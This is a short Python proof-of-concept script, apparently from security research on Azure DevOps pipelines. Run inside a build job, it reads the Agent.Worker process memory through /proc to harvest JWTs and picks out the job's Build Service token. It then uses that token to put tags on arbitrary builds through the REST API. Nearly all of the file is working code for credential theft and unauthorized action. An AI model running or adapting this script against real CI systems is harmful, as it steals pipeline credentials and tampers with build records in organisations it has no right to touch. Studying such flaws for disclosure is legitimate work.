#!/usr/bin/env python3
"""In-job (own hosted VM, own job): recover the job's Build Service token from Agent.Worker memory (as R-1-1b)
and PUT build tag TAG on build ids in TAGIDS. Prints status/ActivityId/UTC only, never a token."""
import os, re, json, base64, datetime, urllib.request, urllib.error
E=os.environ; MK=E.get('MARK','TAGCD'); COLL=E['COLL'].rstrip('/')+'/'; P=E['PROJ']
def out(d): print(MK+'|'+json.dumps(d), flush=True)
def pl(t):
    try: p=t.split('.')[1]; p+='='*(-len(p)%4); return json.loads(base64.urlsafe_b64decode(p))
    except Exception: return None
def http(m,url,h):
    try: r=urllib.request.urlopen(urllib.request.Request(url,method=m,headers=h,data=b'' if m=='PUT' else None),timeout=60); return r.status,dict(r.headers),r.read()
    except urllib.error.HTTPError as e: return e.code,dict(e.headers),e.read()
sat=E.get('SYSTEM_ACCESSTOKEN','')
out({'step':'satPresent','v':bool(sat) and not sat.startswith('$('),'len':len(sat)})
pids=[int(p) for p in os.listdir('/proc') if p.isdigit() and b'Agent.Worker' in (open(f'/proc/{p}/cmdline','rb').read() if os.path.exists(f'/proc/{p}/cmdline') else b'')]
rx=re.compile(rb'eyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{20,}'); found=set()
for pid in pids:
    mem=open(f'/proc/{pid}/mem','rb')
    for line in open(f'/proc/{pid}/maps'):
        a,perm=line.split()[:2]
        if 'r' not in perm: continue
        s,e=(int(x,16) for x in a.split('-'))
        if e-s>512*1024*1024: continue
        try: mem.seek(s); buf=mem.read(e-s)
        except Exception: continue
        for m in rx.finditer(buf): found.add(m.group().decode())
tok=None
for t in found:
    c=pl(t)
    if isinstance(c,dict) and str(c.get('aud')).startswith('499b84ac') and c.get('idtyp')=='fmi':
        st,hd,tx=http('GET',COLL+'_apis/connectionData',{'Authorization':'Bearer '+t,'Accept':'application/json'})
        if st==200: tok=t; out({'step':'mem token','identity':json.loads(tx)['authenticatedUser'].get('providerDisplayName')}); break
for src,t in (('mem',tok),('none',None)):
    for b in [x for x in E.get('TAGIDS','').split(',') if x]:
        h={'Accept':'application/json','Content-Type':'application/json'}
        if t: h['Authorization']='Bearer '+t
        st,hd,tx=http('PUT',f"{COLL}{P}/_apis/build/builds/{b}/tags/{E.get('TAG','release')}?api-version=7.1",h)
        out({'step':'tag','src':src,'build':b,'status':st,'aid':hd.get('ActivityId'),'utc':datetime.datetime.utcnow().strftime('%H:%M:%SZ'),'body':tx[:120].decode(errors='replace')})
